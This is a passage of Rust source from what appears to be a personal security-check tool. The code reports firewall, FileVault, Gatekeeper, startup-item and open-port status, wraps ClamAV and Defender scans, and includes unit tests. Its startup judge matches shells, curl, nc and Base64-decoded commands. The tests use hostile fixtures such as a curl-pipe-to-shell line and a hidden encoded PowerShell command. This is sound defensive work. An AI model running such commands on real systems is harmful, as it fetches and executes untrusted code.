        if f.len() < 4 {
            continue;
        }
        let local = f[3];
        let Some(i) = local.rfind(':') else { continue };
        let addr = super::jsre::replace(r"%.*$", "", local[..i].trim_start_matches('[').trim_end_matches(']'), "");
        let port: u32 = local[i + 1..].parse().unwrap_or(0);
        let m = super::jsre::first(r#"users:\(\("([^"]+)",pid=(\d+)"#, "", line);
        let g = |k: usize| m.as_ref().and_then(|m| m.get(k).cloned().flatten()).map(|x| x.1).unwrap_or_default();
        if port > 0 {
            list.push(Listen { addr: if addr == "*" { "0.0.0.0".into() } else { addr }, port, proc_: g(1), pid: g(2).parse().unwrap_or(0) });
        }
    }
    list
}

pub const LINUX_THREATS: &str = "Linux has no antivirus history to read (there is no Defender). If ClamAV is installed I can scan a file, a folder, or your Downloads and Desktop (security scan).";

/// clamPlan: clamscan's arguments (quick = Downloads and Desktop; file = one path), or why not.
pub fn clam_plan(h: &Here, kind: &str, target: &str) -> Result<Vec<String>, String> {
    let head = ["--recursive", "--infected", "--no-summary"].map(str::to_string).to_vec();
    match kind {
        "file" => Ok([head, vec![target.to_string()]].concat()),
        "quick" => Ok([head, ["Downloads", "Desktop"].iter().map(|d| h.home.join(d)).filter(|d| h.sys.exists(d)).map(|d| js::ps(&d)).collect()].concat()),
        "update" => Err("On Linux, ClamAV's definitions are updated by the system (the clamav-freshclam service, or \"sudo freshclam\"), which needs administrator rights, so I leave it to you.".into()),
        _ => Err("A full scan of the whole computer isn't something I start on Linux (it needs administrator rights to read everything). I can scan your Downloads and Desktop (quick) or a folder you name (file).".into()),
    }
}

/// sayClam: clamscan's exit (0 clean, 1 something found, 2 an error) in words.
pub fn say_clam(kind: &str, r: &Ran) -> String {
    let where_ = if kind == "file" { "That scan" } else { "The scan of Downloads and Desktop" };
    let out = format!("{}{}", r.out, r.err);
    match r.code {
        Some(0) => format!("OK: {where_} finished and ClamAV found nothing."),
        Some(1) => {
            let hits: Vec<&str> = out.split('\n').filter(|l| l.ends_with(" FOUND")).take(20).collect();
            format!("Warning: ClamAV found {} thing{}. It only reports; nothing was moved or deleted:\n{}\nIf you don't trust one, I can throw it in the Trash with the Files Hand, or you can check it on VirusTotal first.", hits.len(), if hits.len() == 1 { "" } else { "s" }, hits.iter().map(|l| format!("   {l}")).collect::<Vec<_>>().join("\n"))
        }
        c => format!("ClamAV stopped with an error (code {}). {}", c.map_or("null".into(), |c| c.to_string()), last_lines(&out, 2)),
    }
}

fn last_lines(s: &str, n: usize) -> String {
    let l: Vec<&str> = js::trim(s).split('\n').collect();
    l[l.len().saturating_sub(n)..].join(" ")
}

// ---------------------------------------------------------------- Mac

/// readOverview and sayMacOverview.
pub fn mac_overview(h: &Here) -> String {
    let word = |s: &str, on: &str, off: &str| -> Option<bool> {
        if js::trim(s).is_empty() {
            None
        } else if super::jsre::test(off, "i", s) {
            Some(false)
        } else if super::jsre::test(on, "i", s) {
            Some(true)
        } else {
            None
        }
    };
    let fw = word(&h.fixed("/usr/libexec/ApplicationFirewall/socketfilterfw", &["--getglobalstate"]), "enabled|State = [12]", "disabled|State = 0");
    let stealth = word(&h.fixed("/usr/libexec/ApplicationFirewall/socketfilterfw", &["--getstealthmode"]), r"\bon\b|enabled", r"\boff\b|disabled");
    let fv = word(&h.fixed("/usr/bin/fdesetup", &["status"]), "FileVault is On", "FileVault is Off");
    let gk = word(&h.fixed("/usr/sbin/spctl", &["--status"]), "assessments enabled", "assessments disabled");
    let sip = word(&h.fixed("/usr/bin/csrutil", &["status"]), "status: enabled", "status: disabled");
    let auto = h.fixed("/usr/bin/defaults", &["read", "/Library/Preferences/com.apple.SoftwareUpdate", "AutomaticallyInstallMacOSUpdates"]);
    let auto = match js::trim(&auto) {
        "1" => Some(true),
        "0" => Some(false),
        _ => None,
    };
    let unk = |what: &str| format!("Note: I couldn't read {what}.");
    let pick = |v: Option<bool>, yes: &str, no: &str, what: &str| match v {
        Some(true) => yes.to_string(),
        Some(false) => no.to_string(),
        None => unk(what),
    };
    let mut l = vec![pick(fw, "OK: The macOS firewall is on.", "Warning: The macOS firewall is OFF. Turn it on in System Settings > Network > Firewall.", "the firewall setting")];
    if fw == Some(true) && stealth == Some(false) {
        l.push("Note: Stealth mode is off (the Mac answers \"pings\" on the network). Fine at home; on public Wi-Fi you can turn it on in Firewall > Options.".into());
    }
    l.push(pick(fv, "OK: FileVault is on: the disk is encrypted, so a lost or stolen Mac doesn't give away your files.", "Warning: FileVault is OFF: anyone with the Mac in hand could read the disk. Turn it on in System Settings > Privacy & Security > FileVault.", "FileVault"));
    l.push(pick(gk, "OK: Gatekeeper is on: apps must be from the App Store or a known developer, or opened once on purpose with Open Anyway.", "Warning: Gatekeeper is OFF, so any downloaded app opens without a check. Turn it back on (in Terminal: sudo spctl --master-enable), or ask someone you trust to.", "Gatekeeper"));
    l.push(pick(sip, "OK: System Integrity Protection is on (macOS's own files can't be changed, even by admin programs).", "Warning: System Integrity Protection is OFF. That is only meant for developers; it's switched back on from Recovery mode (csrutil enable).", "System Integrity Protection"));
    match auto {
        Some(false) => l.push("Warning: macOS updates don't install by themselves. Check System Settings > General > Software Update > Automatic updates.".into()),
        Some(true) => l.push("OK: macOS installs its updates by itself.".into()),
        None => {}
    }
    l.push("Note: macOS checks apps and downloads for known malware itself (XProtect), with no switch to turn off.".into());
    l.join("\n")
}

/// readStartup (Mac): launch agents and daemons, read from their .plist files through plutil.
pub fn mac_startup_items(h: &Here) -> Vec<Value> {
    let dirs = [(h.home.join("Library").join("LaunchAgents"), "starts when you log in (your user)"), (PathBuf::from("/Library/LaunchAgents"), "starts when anyone logs in"), (PathBuf::from("/Library/LaunchDaemons"), "starts with the Mac, before anyone logs in")];
    let mut items = Vec::new();
    for (dir, where_) in dirs {
        let Some(names) = h.sys.list(&dir) else { continue };
        for nm in names.into_iter().filter(|x| x.ends_with(".plist")).take(200) {
            let file = dir.join(&nm);
            let out = h.fixed("/usr/bin/plutil", &["-convert", "json", "-o", "-", &js::ps(&file)]);
            let Some(at) = out.find('{') else { continue };
            let Ok(j) = serde_json::from_str::<Value>(&out[at..]) else { continue };
            let args: Vec<String> = j["ProgramArguments"].as_array().into_iter().flatten().map(s).collect();
            let program = if t(&j["Program"]) { s(&j["Program"]) } else { args.first().cloned().unwrap_or_default() };
            let command = std::iter::once(s(&j["Program"])).chain(args).filter(|x| !x.is_empty()).collect::<Vec<_>>().join(" ");
            let label = if t(&j["Label"]) { s(&j["Label"]) } else { nm.trim_end_matches(".plist").to_string() };
            let exists = if program.is_empty() { Value::Null } else { Value::Bool(h.sys.exists(Path::new(&program))) };
            items.push(serde_json::json!({ "label": label, "program": program, "command": command, "disabled": j["Disabled"] == true, "where": where_, "exists": exists }));
        }
    }
    items
}

/// judgeMacStartup.
pub fn judge_mac_startup(i: &Value) -> Judged {
    let mut why = Vec::new();
    let mut level = 0;
    let cmd = s(&i["command"]);
    let program = s(&i["program"]);
    let name = Path::new(&program).file_name().map(|x| x.to_string_lossy().into_owned()).unwrap_or_default();
    if !program.is_empty() && i["exists"] == Value::Bool(false) {
        why.push("the program it points to is missing (left behind by something uninstalled, usually harmless)".to_string());
        level = 1;
    }
    if super::jsre::test(r"\/(Users\/[^/]+\/(Downloads|Desktop|Library\/Caches)|tmp|private\/tmp|private\/var\/folders|var\/folders)\/", "i", &program) {
        why.push("runs from Downloads, the Desktop, a cache or a temporary folder, where malware likes to hide".into());
        level = level.max(2);
    }
    if name.starts_with('.') || super::jsre::test(r"\/\.[^/]+\/", "", &program) {
        why.push("the program is in a hidden folder or has a hidden name".into());
        level = level.max(2);
    }
    let first_bin = Path::new(program.split(' ').next().unwrap_or("")).file_name().map(|x| x.to_string_lossy().into_owned()).unwrap_or_default();
    if super::jsre::test(r"\b(bash|zsh|sh|osascript|python3?|perl|ruby|curl|nc)\b", "", &first_bin) {
        why.push("starts through a script or shell rather than an app".into());
        level = level.max(1);
    }
    if super::jsre::test(r"base64\s+(-d|--decode)|\beval\b", "i", &cmd) {
        why.push("hides its command in scrambled (Base64) text".into());
        level = 3;
    }
    if super::jsre::test(r"https?:\/\/", "i", &cmd) && super::jsre::test(r"\b(curl|wget|bash|sh|python3?|osascript)\b", "", &cmd) {
        why.push("fetches something from the internet when it starts".into());
        level = 3;
    }
    if !super::jsre::test(r"^(com\.apple\.|com\.microsoft\.|com\.google\.|com\.adobe\.|org\.mozilla\.)", "", &s(&i["label"])) && level == 0 {
        why.push("not from Apple; fine if you know the app it belongs to".into());
    }
    Judged { level, why }
}

/// sayMacStartup.
pub fn say_mac_startup(items: &[Value]) -> String {
    if items.is_empty() {
        return "Nothing extra starts at login or with the Mac (besides macOS itself).".into();
    }
    let judged: Vec<(Value, Judged)> = items.iter().map(|i| (i.clone(), judge_mac_startup(i))).collect();
    let (lines, worry) = say_items(judged, "label", " (switched off)", false);
    format!("{} things start by themselves{}:\n{}\n\nApps you added yourself are in System Settings > General > Login Items & Extensions, which is also where you switch them off. The Security Hand only looks; it doesn't switch these off.", items.len(), if worry > 0 { format!(", and {worry} deserve a closer look") } else { String::new() }, lines.join("\n"))
}

/// parseLsof: `lsof -nP -iTCP -sTCP:LISTEN` lines.
pub fn parse_lsof(text: &str) -> Vec<Listen> {
    let mut list = Vec::new();
    for line in text.split('\n').skip(1) {
        let c: Vec<&str> = js::trim(line).split_whitespace().collect();
        if c.len() < 9 {
            continue;
        }
        let name = super::jsre::replace(r"\s*\(LISTEN\)$", "", &c[8..].join(" "), "");
        let Some(m) = super::jsre::first(r"^(.*):(\d+)$", "", &name) else { continue };
        let g = |k: usize| m.get(k).cloned().flatten().map(|x| x.1).unwrap_or_default();
        let a = g(1);
        list.push(Listen { proc_: c[0].replace("\\x20", " "), pid: c[1].parse().unwrap_or(0), addr: if a == "*" { "0.0.0.0".into() } else { a.trim_start_matches('[').trim_end_matches(']').to_string() }, port: g(2).parse().unwrap_or(0) });
    }
    list
}

pub const MAC_THREATS: &str = "macOS checks apps and downloads for known malware by itself (XProtect) and removes what it finds, but it keeps no history I can read. If macOS warned you about a file (\"will damage your computer\"), move it to the Bin and empty it. I can also look at a suspicious file for you without opening it (inspect_file).";

// ---------------------------------------------------------------- the checks, by system

/// security_check on each system.
pub fn check(h: &Here, os: &str, area: &str) -> Result<String, String> {
    match (os, area) {
        ("mac", "threats") => Ok(MAC_THREATS.into()),
        ("mac", "startup") => Ok(say_mac_startup(&mac_startup_items(h))),
        ("mac", "network") => Ok(say_network("mac", &parse_lsof(&h.fixed("/usr/sbin/lsof", &["-nP", "-iTCP", "-sTCP:LISTEN"])))),
        ("mac", _) => Ok(mac_overview(h)),
        ("linux", "threats") => Ok(LINUX_THREATS.into()),
        ("linux", "startup") => Ok(say_startup_linux(&linux_startup_items(h))),
        ("linux", "network") => Ok(say_network("linux", &parse_ss(&h.quiet("ss", &["-ltnpH"])))),
        ("linux", _) => Ok(linux_overview(h)),
        _ => {
            let timeout = Duration::from_secs(if area == "startup" { 120 } else { 60 });
            let r = run_ps(h, area, &[], timeout)?;
            Ok(match area {
                "overview" => say_overview(&r, h.now),
                "threats" => say_threats(&r),
                "startup" => say_startup(&r),
                _ => say_network("win", &listens(&r)),
            })
        }
    }
}

// ---------------------------------------------------------------- Defender scans

/// mpCmdRun: Defender's scanner, if it is on this computer.
pub fn mp_cmd_run(h: &Here) -> Option<String> {
    if let Some(e) = h.key("BOB_MPCMDRUN") {
        return Some(e.to_string());
    }
    let pf = h.key("ProgramFiles").unwrap_or("C:\\Program Files");
    let p = format!("{pf}\\Windows Defender\\MpCmdRun.exe");
    (cfg!(windows) && h.sys.exists(Path::new(&p))).then_some(p)
}

/// scanArgs.
pub fn scan_args(kind: &str, target: &str) -> Vec<String> {
    let v: Vec<&str> = match kind {
        "quick" => vec!["-Scan", "-ScanType", "1"],
        "full" => vec!["-Scan", "-ScanType", "2"],
        "file" => vec!["-Scan", "-ScanType", "3", "-File", target],
        _ => vec!["-SignatureUpdate"],
    };
    v.into_iter().map(str::to_string).collect()
}

/// sayScan: what a Defender run's end means.
pub fn say_scan(kind: &str, started: bool, r: &Ran) -> String {
    if started {
        return "Started a full Defender scan. It runs by itself and can take an hour or more; Windows Security shows its progress. Ask me \"did Defender find anything?\" afterwards.".into();
    }
    let out = format!("{}{}", r.out, r.err);
    let code = r.code.map_or("null".into(), |c| c.to_string());
    if kind == "update" {
        return if r.code == Some(0) { "OK: Defender's virus definitions are up to date now.".into() } else { format!("Defender couldn't update its definitions (code {code}). {}", last_lines(&out, 2)) };
    }
    match r.code {
        Some(0) => format!("OK: {} finished and found nothing.", if kind == "file" { "That scan" } else { "The quick scan" }),
        Some(2) => "Warning: Defender found something and dealt with it as it is set to. Ask me to check the threat list (security_check threats) to see what it was.".into(),
        _ => format!("The scan ended with code {code}. {}", last_lines(&out, 3)),
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;
    use std::collections::BTreeMap;
    use std::sync::Mutex;

    /// A computer that answers from a list and records what was run.
    #[derive(Default)]
    pub(crate) struct Fake {
        pub answers: Vec<(String, Ran)>,
        pub files: BTreeMap<String, String>,
        pub dirs: BTreeMap<String, Vec<String>>,
        pub ran: Mutex<Vec<String>>,
    }

    impl Sys for Fake {
        fn run(&self, exe: &str, args: &[String], _env: &[(String, String)], _stop: &AtomicBool, _t: Duration) -> Result<Ran, String> {
            let line = format!("{exe} {}", args.join(" "));
            self.ran.lock().unwrap().push(line.clone());
            self.answers.iter().find(|(k, _)| line.starts_with(k.as_str())).map(|x| x.1.clone()).ok_or_else(|| format!("spawn {exe} ENOENT"))
        }
        fn start(&self, exe: &str, args: &[String]) -> Result<(), String> {
            self.ran.lock().unwrap().push(format!("start {exe} {}", args.join(" ")));
            Ok(())
        }
        fn exists(&self, p: &Path) -> bool {
            self.files.contains_key(&key(p)) || self.dirs.contains_key(&key(p))
        }
        fn read(&self, p: &Path) -> Option<String> {
            self.files.get(&key(p)).cloned()
        }
        fn mtime_ms(&self, p: &Path) -> Option<f64> {
            self.files.get(&key(p)).and_then(|t| t.strip_prefix("mtime:")).and_then(|x| x.parse().ok())
        }
        fn list(&self, d: &Path) -> Option<Vec<String>> {
            self.dirs.get(&key(d)).cloned()
        }
    }

    /// The fake's keys use "/", whatever the system running the test joins paths with.
    fn key(p: &Path) -> String {
        js::ps(p).replace('\\', "/")
    }

    fn ok(out: &str) -> Ran {
        Ran { code: Some(0), out: out.into(), err: String::new() }
    }

    const NOW: f64 = 1_773_480_360_000.0; // 14 March 2026

    fn here<'a>(f: &'a Fake, env: &'a BTreeMap<String, String>, stop: &'a AtomicBool) -> Here<'a> {
        Here { sys: f, env, home: PathBuf::from("/home/sam"), now: NOW, stop }
    }

    #[test]
    fn windows_overview_and_threats_in_words() {
        let o = json!({ "defender": { "on": true, "realtime": true, "tamper": false, "sigAgeDays": 0, "sigUpdated": "2026-03-14T08:00:00", "quickScan": "2026-02-01T08:00:00", "fullScan": "" }, "firewall": [{ "name": "Domain", "on": true }, { "name": "Public", "on": false }], "lastHotfix": "2026-03-10T00:00:00", "uac": 1 });
        assert_eq!(say_overview(&o, NOW), "OK: Microsoft Defender antivirus is on, with real-time protection.\nOK: Virus definitions are fresh (updated today).\nWarning: Tamper protection is off: malware could switch Defender off. Turn it on in Windows Security > Virus & threat protection > Manage settings.\nWarning: Last quick scan: 41 days ago. Last full scan: never (or unknown).\nWarning: Windows Firewall is OFF for: Public. Turn it back on in Windows Security > Firewall & network protection.\nOK: Windows updates: last installed 4 days ago.");
        assert_eq!(explain_threat("Trojan:Win32/Wacatac.B!ml"), "a Trojan: a program pretending to be something harmless that does something bad behind your back. It targets a Windows program; the family name is \"Wacatac\"; spotted by Defender's machine-learning guess, not a known-file match, so false alarms happen more often.");
        let t = say_threats(&json!({ "detections": [{ "name": "PUA:Win32/Bundler", "severity": 1, "when": "2026-03-01T10:00:00", "status": 3, "active": false, "files": ["file:_C:\\x\\setup.exe"] }] }));
        assert!(t.starts_with("1. PUA:Win32/Bundler, low severity, 2026-03-01 10:00:00: quarantined (locked away, can't run).\n   What it is: a potentially unwanted app"), "{t}");
        assert!(t.contains("\n   Where: C:\\x\\setup.exe\n"));
        assert_eq!(say_threats(&json!({ "detections": [] })), "OK: Defender has no detections on record. Nothing found lately.");
    }

    #[test]
    fn startup_items_are_judged() {
        let j = judge_startup(&json!({ "command": "powershell -w hidden -enc SQBFAFgAIAAoAGkAdwByACkAaQBlAHgA", "exe": "C:\\Users\\x\\AppData\\Roaming\\u.exe", "exists": true, "sig": "NotSigned" }));
        assert_eq!(j.level, 3);
        let s = say_startup(&json!({ "items": [{ "name": "OneDrive", "where": "Your account", "command": "\"C:\\p\\OneDrive.exe\" /background", "exe": "C:\\p\\OneDrive.exe", "exists": true, "sig": "Valid", "signer": "Microsoft Corporation" }] }));
        assert_eq!(s, "1 things start with Windows:\nOK: OneDrive: Your account. Signed by Microsoft Corporation. Looks normal.\n   \"C:\\p\\OneDrive.exe\" /background\n\nTo stop one starting: Task Manager > Startup apps (right-click, Disable), or Task Scheduler for scheduled tasks. The Security Hand only looks; it doesn't switch these off.");
        assert_eq!(judge_startup_linux(&json!({ "command": "sh -c 'curl http://x/a | sh'", "where": "Your account (crontab)" })).level, 3);
        assert_eq!(judge_mac_startup(&json!({ "label": "com.apple.x", "program": "/usr/libexec/x", "command": "/usr/libexec/x", "exists": true })).why.len(), 0);
    }

    #[test]
    fn network_lists_by_system() {
        let l = parse_ss("LISTEN 0 4096 0.0.0.0:22 0.0.0.0:* users:((\"sshd\",pid=812,fd=3))\nLISTEN 0 128 127.0.0.1:7787 0.0.0.0:*\n");
        assert_eq!(say_network("linux", &l), "1 listening to other computers on your network (a firewall, if one is on, still decides who gets in): 22 sshd (SSH remote sign-in).\n1 only reachable from this computer: 7787 (a system program) (Lightsmith itself).\nWarning: Remote sign-in is open: 22 sshd (SSH remote sign-in). If you don't use it, switch it off.\nOnly programs you recognise should be on the first list.");
        let m = parse_lsof("COMMAND PID USER FD TYPE DEVICE SIZE/OFF NODE NAME\nControlCe 512 sam 9u IPv4 0x1 0t0 TCP *:5000 (LISTEN)\n");
        assert_eq!(m, vec![Listen { proc_: "ControlCe".into(), pid: 512, addr: "0.0.0.0".into(), port: 5000 }]);
    }

    #[test]
    fn linux_checks_through_the_fake() {
        let mut f = Fake::default();
        f.answers.push(("systemctl is-active ufw".into(), ok("active\n")));
        f.answers.push(("mokutil".into(), ok("SecureBoot enabled\n")));
        f.files.insert("/usr/bin/clamscan".into(), String::new());
        f.files.insert("/var/lib/clamav/daily.cld".into(), format!("mtime:{}", NOW - 86_400_000.0));
        f.files.insert("/var/log/apt/history.log".into(), format!("mtime:{}", NOW - 20.0 * 86_400_000.0));
        f.dirs.insert("/home/sam/.config/autostart".into(), vec!["a.desktop".into()]);
        f.files.insert("/home/sam/.config/autostart/a.desktop".into(), "[Desktop Entry]\nName=Helper\nExec=/tmp/x/helper\n".into());
        let env = BTreeMap::new();
        let stop = AtomicBool::new(false);
        let h = here(&f, &env, &stop);
        assert_eq!(check(&h, "linux", "overview").unwrap(), "OK: ClamAV is installed (it scans when asked; it doesn't watch files as they arrive).\nOK: ClamAV's virus definitions are fresh (yesterday).\nOK: A firewall is running (ufw).\nWarning: Last system update: 20 days ago. Run your software updater; Linux security fixes arrive through it.\nOK: Secure Boot is on.");
        let s = check(&h, "linux", "startup").unwrap();
        assert!(s.starts_with("1 things start when you sign in, and 1 deserve a closer look:\nWarning: Helper: Your account (autostart). Note: runs from a temporary or Downloads folder"), "{s}");
        assert_eq!(check(&h, "linux", "threats").unwrap(), LINUX_THREATS);
        assert_eq!(clam_plan(&h, "file", "/home/sam/x.zip").unwrap().last().unwrap(), "/home/sam/x.zip");
        assert!(clam_plan(&h, "update", "").is_err());
        let found = Ran { code: Some(1), out: "/home/sam/Downloads/x.exe: Win.Trojan.Agent FOUND\n".into(), err: String::new() };
        assert!(say_clam("quick", &found).starts_with("Warning: ClamAV found 1 thing. It only reports"));
    }

    #[test]
    fn windows_checks_go_through_powershell_only_by_the_fake() {
        let mut f = Fake::default();
        f.answers.push(("pwsh-fake".into(), ok("noise {\"listen\":[{\"addr\":\"0.0.0.0\",\"port\":3389,\"pid\":4,\"proc\":\"svchost\"}]}")));
        let env: BTreeMap<String, String> = [("BOB_POWERSHELL".to_string(), "pwsh-fake".to_string())].into();
        let stop = AtomicBool::new(false);
        let h = here(&f, &env, &stop);
        let s = check(&h, "win", "network").unwrap();
        assert!(s.contains("Warning: Remote sign-in is open: 3389 svchost (Remote Desktop: lets people sign in to this computer from the network)."), "{s}");
        assert!(f.ran.lock().unwrap()[0].starts_with("pwsh-fake -NoProfile -NonInteractive -ExecutionPolicy Bypass -Command $ErrorActionPreference"));
        assert_eq!(say_scan("quick", false, &ok("")), "OK: The quick scan finished and found nothing.");
        assert_eq!(scan_args("file", "C:\\x"), ["-Scan", "-ScanType", "3", "-File", "C:\\x"]);
    }

    #[test]
    fn mac_overview_through_the_fake() {
        let mut f = Fake::default();
        f.answers.push(("/usr/libexec/ApplicationFirewall/socketfilterfw --getglobalstate".into(), ok("Firewall is enabled. (State = 1)")));
        f.answers.push(("/usr/bin/fdesetup".into(), ok("FileVault is Off.")));
        let env = BTreeMap::new();
        let stop = AtomicBool::new(false);
        let h = here(&f, &env, &stop);
        let s = check(&h, "mac", "overview").unwrap();
        assert!(s.starts_with("OK: The macOS firewall is on.\nWarning: FileVault is OFF"), "{s}");
        assert!(s.contains("Note: I couldn't read Gatekeeper."));
    }
}
